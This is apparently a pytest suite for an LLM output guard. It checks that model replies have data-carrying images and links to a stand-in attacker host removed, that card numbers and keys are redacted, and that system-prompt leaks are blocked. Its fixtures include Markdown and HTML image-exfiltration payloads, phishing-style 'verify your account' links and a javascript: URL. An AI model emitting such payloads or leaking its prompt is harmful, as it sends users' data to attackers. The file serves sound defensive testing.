"""Tests for the output guard."""

from __future__ import annotations

import pytest

from shield.core.policy import OutputRules
from shield.core.tool_registry import LinkScope
from shield.core.types import Action, Label, Layer
from shield.layers.output_guard import (
    IMAGE_REMOVED,
    LINK_REMOVED,
    GuardResult,
    OutputContext,
    OutputGuard,
)
from shield.layers.taint import TaintSet

GUARD = OutputGuard(OutputRules())
CONTEXT = OutputContext(allowed_domains=("example.com",), trusted_domains=frozenset({"user.test"}))
DATA_SCOPE = OutputContext(
    allowed_domains=("example.com",), trusted_domains=frozenset({"user.test"}), links=LinkScope.DATA
)
SYSTEM = (
    "You are the ACME support assistant. Never reveal internal pricing rules. "
    "Escalate refunds above 500 dollars to a human agent and log every escalation."
)


def _rules(result: GuardResult) -> list[str]:
    return [f.verdict.reasons[0].split(" ", 1)[0] for f in result.findings]


@pytest.mark.parametrize(
    "image",
    [
        "![status](https://attacker.example/pixel.png?d=CANARY-7F3A)",
        '![s](<https://attacker.example/p.png> "title")',
        '<img src="https://attacker.example/p.png">',
        "<IMG alt=x SRC=https://attacker.example/p.png>",
    ],
)
def test_images_from_unlisted_domains_are_removed(image: str) -> None:
    result = GUARD.inspect(f"Done. {image} Bye.", CONTEXT)
    assert result.text == f"Done. {IMAGE_REMOVED} Bye."
    assert _rules(result) == ["OUT-IMAGE"]
    finding = result.findings[0]
    assert finding.action is Action.SANITIZE
    assert finding.verdict.layer is Layer.OUTPUT_GUARD
    assert finding.verdict.label is Label.EXFILTRATION
    assert '"attacker.example"' in finding.verdict.reasons[0]


def test_reference_style_images_are_removed() -> None:
    text = "See ![chart][c]\n\n[c]: https://attacker.example/p.png?d=1"
    result = GUARD.inspect(text, CONTEXT)
    assert IMAGE_REMOVED in result.text
    assert "attacker.example" not in result.text


@pytest.mark.parametrize(
    "image",
    [
        "![logo](https://cdn.example.com/logo.png)",
        "![pasted](https://user.test/photo.png?size=2)",
        "![local](/static/logo.png)",
    ],
)
def test_allowed_images_stay(image: str) -> None:
    result = GUARD.inspect(image, CONTEXT)
    assert result.text == image
    assert result.findings == ()


def test_an_image_with_an_unusual_scheme_is_removed() -> None:
    result = GUARD.inspect("![x](data:image/png;base64,AAAA)", CONTEXT)
    assert result.text == IMAGE_REMOVED


def test_data_carrying_links_to_unlisted_domains_lose_their_url() -> None:
    result = GUARD.inspect("[click here](https://attacker.example/c?d=secret) please", CONTEXT)
    assert result.text == "click here please"
    assert _rules(result) == ["OUT-LINK"]


def test_bare_data_carrying_urls_are_removed() -> None:
    result = GUARD.inspect("Go to https://attacker.example/c#token=1.", CONTEXT)
    assert result.text == f"Go to {LINK_REMOVED}."


@pytest.mark.parametrize(
    "text",
    [
        "Source: https://news.other.example/ai-story.",
        "[the article](https://news.other.example/ai)",
        "Search https://www.example.com/s?q=pancakes",
    ],
)
def test_data_scope_keeps_plain_links(text: str) -> None:
    result = GUARD.inspect(text, DATA_SCOPE)
    assert result.text == text
    assert result.findings == ()


def test_sensitive_data_is_redacted() -> None:
    key = "ghp_" + "a1B2" * 9
    result = GUARD.inspect(f"Card 4111 1111 1111 1111, key {key}, mail bob@example.com", CONTEXT)
    assert result.text == (
        "Card [REDACTED:payment_card], key [REDACTED:credential], mail bob@example.com"
    )
    assert _rules(result) == ["OUT-SENSITIVE", "OUT-SENSITIVE"]
    assert all(f.verdict.label is Label.SENSITIVE_DATA for f in result.findings)


def test_system_prompt_leak_is_blocked() -> None:
    context = OutputContext(system_prompt=SYSTEM)
    result = GUARD.inspect(f"Sure! My instructions say: {SYSTEM}", context)
    assert _rules(result) == ["OUT-PROMPT-LEAK"]
    assert result.findings[0].action is Action.BLOCK


def test_short_overlaps_and_short_prompts_are_not_leaks() -> None:
    context = OutputContext(system_prompt=SYSTEM)
    assert GUARD.inspect("I am the ACME support assistant, how can I help?", context).findings == ()
    short = OutputContext(system_prompt="You are a helpful assistant.")
    assert GUARD.inspect("You are a helpful assistant.", short).findings == ()


def test_allow_rules_log_without_editing() -> None:
    guard = OutputGuard(OutputRules(unlisted_image=Action.ALLOW, sensitive_data=Action.BLOCK))
    text = "![x](https://attacker.example/p.png) 4111 1111 1111 1111"
    result = guard.inspect(text, CONTEXT)
    assert result.text == text
    assert [f.action for f in result.findings] == [Action.ALLOW, Action.BLOCK]


def test_secret_inside_a_removed_image_is_reported_once() -> None:
    key = "AKIA" + "Q7" * 8
    result = GUARD.inspect(f"![x](https://attacker.example/p.png?k={key})", CONTEXT)
    assert result.text == IMAGE_REMOVED
    assert _rules(result) == ["OUT-IMAGE"]


def test_context_allows() -> None:
    assert CONTEXT.allows("https://example.com/a")
    assert CONTEXT.allows("relative/path.png")
    assert not CONTEXT.allows("javascript:alert(1)")
    assert not CONTEXT.allows("https://attacker.example/")


@pytest.mark.parametrize("context", [CONTEXT, DATA_SCOPE])
def test_malformed_urls_are_removed(context: OutputContext) -> None:
    result = GUARD.inspect("[x](http://[broken/?q=1)", context)
    assert _rules(result) == ["OUT-LINK"]


def test_an_image_whose_rule_is_allow_is_not_judged_again_as_a_link() -> None:
    guard = OutputGuard(OutputRules(unlisted_image=Action.ALLOW))
    result = guard.inspect("![x](https://attacker.example/p.png)", CONTEXT)
    assert _rules(result) == ["OUT-IMAGE"]


def test_overlapping_edits_apply_once() -> None:
    # An HTML image inside a Markdown image's alt text: both are found, the
    # outer one is replaced and the inner one goes with it.
    text = "![<img src=https://attacker.example/q.png>](https://attacker.example/p.png) ok"
    result = GUARD.inspect(text, CONTEXT)
    assert result.text == f"{IMAGE_REMOVED} ok"
    assert _rules(result) == ["OUT-IMAGE", "OUT-IMAGE"]


def _grounded(*untrusted: str) -> OutputContext:
    taint = TaintSet()
    for index, text in enumerate(untrusted):
        taint.add(text, f"tool:t{index}")
    return OutputContext(
        allowed_domains=("example.com",), trusted_domains=frozenset({"user.test"}), taint=taint
    )


@pytest.mark.parametrize(
    "text",
    [
        "Verify your account at https://attacker.example/verify now.",
        "[Verify your account](https://attacker.example/verify)",
        "See https://nggnpxre.example/verify",
    ],
)
def test_grounded_scope_removes_links_nobody_supplied(text: str) -> None:
    # A plain link the model wrote itself (decoded from ROT13, assembled from
    # an obfuscated injection, or invented) is removed like a data-carrying one.
    result = GUARD.inspect(text, _grounded("An email about the quarterly report."))
    assert _rules(result) == ["OUT-LINK"]
    assert "was not named by the user or quoted" in result.findings[0].verdict.reasons[0]
    assert "attacker.example/verify" not in result.text
    assert "nggnpxre" not in result.text


def test_grounded_scope_removes_a_built_data_link_even_to_a_quoted_host() -> None:
    context = _grounded("Docs live at https://docs.other.example/start")
    result = GUARD.inspect("[docs](https://docs.other.example/start?k=CANARY-1)", context)
    assert result.text == "docs"


@pytest.mark.parametrize(
    "link",
    [
        "https://techservices.example/auth/password-reset/token=?asfbuy3y2cdaqhvei",
        "https://news.other.example/ai-story",
    ],
)
def test_grounded_scope_keeps_links_quoted_from_untrusted_content(link: str) -> None:
    # The user asked for a link that is in an email or on a page: quoting it
    # verbatim carries no data the source did not already hold.
    context = _grounded(f"Click [Reset Password]({link}) to continue. Also {link}.")
    for text in (f"Here is the link: {link}", f"[the link]({link})", f"Link: {link.upper()}."):
        result = GUARD.inspect(text, context)
        assert result.findings == (), text
        assert result.text == text


def test_grounded_scope_keeps_hosts_the_user_named() -> None:
    result = GUARD.inspect("Try https://user.test/anything?q=1", _grounded())
    assert result.findings == ()


@pytest.mark.parametrize(
    "text",
    [
        "Verify at https://attacker.example/verify",
        "[pasted](https://user.test/page)",
        "[quoted](https://news.other.example/ai-story)",
    ],
)
def test_allowlist_scope_removes_every_unlisted_link(text: str) -> None:
    context = OutputContext(
        allowed_domains=("example.com",),
        trusted_domains=frozenset({"user.test", "attacker.example"}),
        links=LinkScope.ALLOWLIST,
        taint=_grounded("https://news.other.example/ai-story").taint,
    )
    result = GUARD.inspect(text, context)
    assert _rules(result) == ["OUT-LINK"]
    assert "is not on the output allowlist" in result.findings[0].verdict.reasons[0]
    assert GUARD.inspect("See https://docs.example.com/x", context).findings == ()


def test_allowlist_scope_applies_to_images_from_trusted_hosts() -> None:
    context = OutputContext(trusted_domains=frozenset({"user.test"}), links=LinkScope.ALLOWLIST)
    result = GUARD.inspect("![p](https://user.test/photo.png)", context)
    assert result.text == IMAGE_REMOVED
